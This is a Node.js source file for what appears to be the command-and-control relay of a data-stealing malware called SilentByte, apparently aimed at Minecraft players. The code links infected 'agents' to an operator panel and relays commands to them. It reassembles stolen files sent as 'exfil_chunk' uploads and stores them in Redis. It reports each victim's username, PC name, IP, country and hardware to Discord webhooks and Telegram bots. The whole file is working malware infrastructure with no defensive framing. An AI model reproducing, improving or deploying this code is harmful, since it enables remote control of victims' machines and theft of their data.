const http = require('http');
const { WebSocketServer, WebSocket } = require('ws');

const PORT = Number(process.env.PORT) || 10000;
const BUFFER_CAP = 4000;
const EVENT_CAP = 2000;
const ZIP_CAP = 64;
const CHUNK_CAP = 400;
const REST_URL = (process.env.UPSTASH_REDIS_REST_URL || process.env.UPSTASH_REST_URL || '').replace(/\/+$/, '');
const REST_TOKEN = process.env.UPSTASH_REDIS_REST_TOKEN || process.env.UPSTASH_REST_TOKEN || '';
const PERSIST = Boolean(REST_URL && REST_TOKEN);

const server = http.createServer(function (req, res) {
  res.writeHead(200, { 'content-type': 'text/plain; charset=utf-8' });
  res.end('silentbyte relay alive\n');
});

const wss = new WebSocketServer({ server, maxPayload: 2 * 1024 * 1024 });

const backlog = [];
const pendingZips = new Map();

function sendRaw(ws, raw) {
  if (ws.readyState === WebSocket.OPEN) ws.send(raw);
}

function pushBacklog(raw) {
  backlog.push(raw);
  if (backlog.length > BUFFER_CAP) backlog.shift();
}

function decode(raw) {
  try {
    return JSON.parse(raw.toString());
  } catch (_) {
    return null;
  }
}

async function ustash(commandPath) {
  try {
    const res = await fetch(REST_URL + '/' + commandPath, {
      headers: { authorization: 'Bearer ' + REST_TOKEN }
    });
    if (!res.ok) return null;
    const body = await res.json();
    return body && body.result !== undefined ? body.result : null;
  } catch (_) {
    return null;
  }
}

function enc(s) {
  return encodeURIComponent(String(s));
}

let notifyConfig = { on: false, discord: '', tgToken: '', tgChat: '' };

async function loadNotifyConfig() {
  if (!PERSIST) return;
  const raw = await ustash('get/sb:notify');
  if (!raw) return;
  try {
    const c = JSON.parse(raw);
    notifyConfig = {
      on: Boolean(c.on),
      discord: typeof c.discord === 'string' ? c.discord : '',
      tgToken: typeof c.tgToken === 'string' ? c.tgToken : '',
      tgChat: typeof c.tgChat === 'string' ? c.tgChat : ''
    };
  } catch (_) {}
}

async function saveNotifyConfig(c) {
  notifyConfig = {
    on: Boolean(c.on),
    discord: typeof c.discord === 'string' ? c.discord : '',
    tgToken: typeof c.tgToken === 'string' ? c.tgToken : '',
    tgChat: typeof c.tgChat === 'string' ? c.tgChat : ''
  };
  if (PERSIST) await ustash('set/sb:notify/' + enc(JSON.stringify(notifyConfig)));
}

function hitText(msg) {
  const p = msg.payload && typeof msg.payload === 'object' ? msg.payload : {};
  const who = msg.from || 'unknown';
  const mc = p.minecraft && typeof p.minecraft === 'object' ? p.minecraft : {};
  const lines = [
    'SilentByte Hit',
    'User: ' + (mc.username || p.username || who),
    'PC: ' + (p.pc_name || '-'),
    'IP: ' + (p.ip || '-'),
    'Country: ' + (p.country || '-'),
    'OS: ' + (p.os_version || p.os || '-'),
    'CPU: ' + (p.cpu || '-'),
    'RAM: ' + (p.ram_gb != null ? p.ram_gb + ' GB' : '-'),
    'Java: ' + (p.java || '-'),
    'Type: ' + (p.type || '-'),
    'Time: ' + (p.hit_time || new Date().toISOString())
  ];
  return lines.join('\n');
}

async function dispatchHit(msg) {
  const cfg = notifyConfig;
  if (!cfg.on) return;
  const text = hitText(msg);
  if (cfg.discord && /^https:\/\/discord\.com\/api\/webhooks\//.test(cfg.discord)) {
    try {
      await fetch(cfg.discord, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ content: '@everyone\n```' + text + '```' })
      });
    } catch (_) {}
  }
  if (cfg.tgToken && cfg.tgChat) {
    try {
      await fetch('https://api.telegram.org/bot' + cfg.tgToken + '/sendMessage', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ chat_id: cfg.tgChat, text: text })
      });
    } catch (_) {}
  }
}

async function persistEvent(raw) {
  if (!PERSIST) return;
  await ustash('lpush/sb:events/' + enc(raw));
  await ustash('ltrim/sb:events/0/' + (EVENT_CAP - 1));
}

function chunkKey(key, index) {
  return 'sb:chk:' + key + ':' + index;
}

async function persistZipComplete(key, from, name, total, chunks) {
  const pieces = [];
  for (let i = 0; i < total; i++) {
    pieces.push(makeChunkMessage(from, name, total, i, chunks.get(i) || ''));
  }
  if (PERSIST) {
    for (let i = 0; i < total; i++) {
      await ustash('set/' + enc(chunkKey(key, i)) + '/' + enc(pieces[i]));
    }
    await persistEvent(JSON.stringify({
      id: 's-' + Math.random().toString(36).slice(2),
      from: from,
      type: 'zip_done',
      payload: { name: name, total: total, key: key }
    }));
  }
  return pieces;
}

function makeChunkMessage(from, name, total, index, data) {
  return JSON.stringify({
    id: 's-' + Math.random().toString(36).slice(2),
    from: from,
    type: 'exfil_chunk',
    payload: { name: name, index: index, total: total, data: data }
  });
}

async function onExfilChunk(msg, raw) {
  const p = msg.payload && typeof msg.payload === 'object' ? msg.payload : {};
  const from = msg.from || 'unknown';
  const name = p.name || 'SilentByte.zip';
  const total = Number(p.total) | 0;
  const index = Number(p.index) | 0;
  const key = from + '|' + name;

  if (PERSIST && total > 0 && total <= CHUNK_CAP) {
    let entry = pendingZips.get(key);
    if (!entry) {
      if (pendingZips.size >= ZIP_CAP) {
        const oldest = pendingZips.keys().next().value;
        pendingZips.delete(oldest);
      }
      entry = { from: from, name: name, total: total, chunks: new Map() };
      pendingZips.set(key, entry);
    }
    entry.total = total;
    entry.chunks.set(index, p.data || '');
    if (entry.chunks.size >= entry.total) {
      const done = entry;
      pendingZips.delete(key);
      const pieces = await persistZipComplete(key, done.from, done.name, done.total, done.chunks);
      for (const piece of pieces) {
        pushBacklog(piece);
        broadcastFrom('panel', piece, null);
      }
    }
  } else {
    pushBacklog(raw);
  }
}

function broadcastFrom(role, text, target, except) {
  for (const peer of wss.clients) {
    if (peer === except) continue;
    if (peer.readyState !== WebSocket.OPEN) continue;
    if (!peer.role || peer.role !== role) continue;
    if (target && role === 'agent' && peer.agentId && peer.agentId !== target) continue;
    sendRaw(peer, text);
  }
}

async function replayToPanel(ws) {
  const seen = new Set();
  if (PERSIST) {
    const events = await ustash('lrange/sb:events/0/-1');
    if (Array.isArray(events)) {
      for (let i = events.length - 1; i >= 0; i--) {
        const raw = events[i];
        if (typeof raw !== 'string') continue;
        seen.add(raw);
        const msg = decode(raw);
        if (!msg) continue;
        if (msg.type === 'zip_done') {
          const key = msg.payload && msg.payload.key;
          const total = Number(msg.payload && msg.payload.total) | 0;
          if (!key || total <= 0 || total > CHUNK_CAP) continue;
          const keys = [];
          for (let j = 0; j < total; j++) keys.push(chunkKey(key, j));
          const pieces = await ustash('mget/' + keys.map(enc).join('/'));
          if (!Array.isArray(pieces)) continue;
          for (const piece of pieces) {
            if (!piece) continue;
            sendRaw(ws, piece);
            seen.add(piece);
          }
        } else {
          sendRaw(ws, raw);
        }
      }
    }
  }
  for (const item of backlog) {
    if (seen.has(item)) continue;
    sendRaw(ws, item);
  }
}

wss.on('connection', function (ws) {
  ws.role = null;
  ws.isAlive = true;

  ws.on('pong', function () {
    ws.isAlive = true;
  });

  ws.on('message', function (raw) {
    const msg = decode(raw);
    if (!msg || typeof msg.type !== 'string') return;

    if (msg.type === 'panel_hello') {
      ws.role = 'panel';
      replayToPanel(ws);
      sendRaw(ws, JSON.stringify({ id: 's-' + Math.random().toString(36).slice(2), from: 'relay', type: 'notify_config', payload: notifyConfig }));
      return;
    }

    if (ws.role === 'panel' && msg.type === 'notify_config') {
      saveNotifyConfig(msg.payload || {});
      broadcastFrom('panel', raw, null, ws);
      return;
    }

    if (!ws.role) {
      if (msg.type === 'agent_hello') ws.role = 'agent';
      else return;
    }

    if (ws.role === 'agent') {
      ws.agentId = msg.from || ws.agentId || null;
      if (msg.type === 'agent_hello') {
        pushBacklog(raw);
        persistEvent(raw);
        dispatchHit(msg);
      } else if (msg.type === 'exfil_chunk') {
        onExfilChunk(msg, raw);
      } else {
        pushBacklog(raw);
      }
    }

    const target = typeof msg.target === 'string' ? msg.target : null;
    const text = raw.toString();
    const opposite = ws.role === 'agent' ? 'panel' : 'agent';
    broadcastFrom(opposite, text, target, ws);
  });

  ws.on('close', function () {
    if (ws.role !== 'agent' || !ws.agentId) return;
    const text = JSON.stringify({
      id: 's-' + Math.random().toString(36).slice(2),
      from: ws.agentId,
      type: 'agent_offline',
      payload: {}
    });
    broadcastFrom('panel', text, null, null);
  });
});

const heartbeat = setInterval(function () {
  for (const ws of wss.clients) {
    if (!ws.isAlive) {
      ws.terminate();
      continue;
    }
    ws.isAlive = false;
    ws.ping();
  }
}, 30000);

wss.on('close', function () {
  clearInterval(heartbeat);
});

loadNotifyConfig().then(function () {
  server.listen(PORT, '0.0.0.0', function () {
    console.log('silentbyte relay listening on :' + PORT + (PERSIST ? ' [persistent]' : ' [ram]'));
  });
});
